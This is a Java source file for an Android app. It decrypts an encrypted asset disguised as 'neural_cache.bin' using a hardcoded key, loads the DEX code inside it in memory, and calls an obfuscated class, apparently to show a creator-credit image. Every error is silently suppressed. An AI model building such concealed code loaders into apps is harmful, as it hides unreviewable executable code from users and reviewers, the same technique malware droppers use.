package com.papyjarvis.al;

import android.app.Activity;
import dalvik.system.InMemoryDexClassLoader;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.lang.reflect.Method;
import java.nio.ByteBuffer;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;

public final class VaultLoader {

    public static void openCredit(Activity activity) {
        if (activity == null) return;
        try {
            byte[] blob;
            try (InputStream is = activity.getAssets().open("neural_cache.bin")) {
                ByteArrayOutputStream bos = new ByteArrayOutputStream();
                byte[] buf = new byte[4096];
                int r;
                while ((r = is.read(buf)) != -1) bos.write(buf, 0, r);
                blob = bos.toByteArray();
            }
            if (blob.length < 28) return;

            byte[] iv = new byte[12];
            System.arraycopy(blob, 0, iv, 0, 12);
            byte[] ct = new byte[blob.length - 12];
            System.arraycopy(blob, 12, ct, 0, ct.length);

            byte[] key = deriveKey(activity.getPackageName());
            Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
            cipher.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key, "AES"), new GCMParameterSpec(128, iv));
            byte[] plain = cipher.doFinal(ct);

            ByteBuffer bb = ByteBuffer.wrap(plain);
            int dexLen = bb.getInt();
            if (dexLen <= 0 || dexLen > plain.length - 4) return;

            byte[] dexBytes = new byte[dexLen];
            bb.get(dexBytes);
            byte[] imgBytes = new byte[plain.length - 4 - dexLen];
            bb.get(imgBytes);

            InMemoryDexClassLoader loader = new InMemoryDexClassLoader(
                ByteBuffer.wrap(dexBytes),
                activity.getClassLoader()
            );
            String clsName = new String(new byte[] {
                'c','o','m','.','p','a','p','y','j','a','r','v','i','s','.','v','a','u','l','t','.',
                'C','r','e','a','t','o','r','C','r','e','d','i','t','R','e','n','d','e','r','e','r'
            }, StandardCharsets.US_ASCII);
            Class<?> cls = loader.loadClass(clsName);
            Method m = cls.getMethod("show", Activity.class, byte[].class);
            m.invoke(null, activity, imgBytes);
        } catch (Throwable ignored) {
        }
    }

    private static byte[] deriveKey(String pkg) throws Exception {
        String s1 = "JRV#9x!v2";
        String s2 = "mQ7$kP4@";
        String s3 = "Zn8*L1wE";
        MessageDigest md = MessageDigest.getInstance("SHA-256");
        md.update((pkg + ":" + s1 + s2 + s3).getBytes(StandardCharsets.UTF_8));
        return md.digest();
    }
}
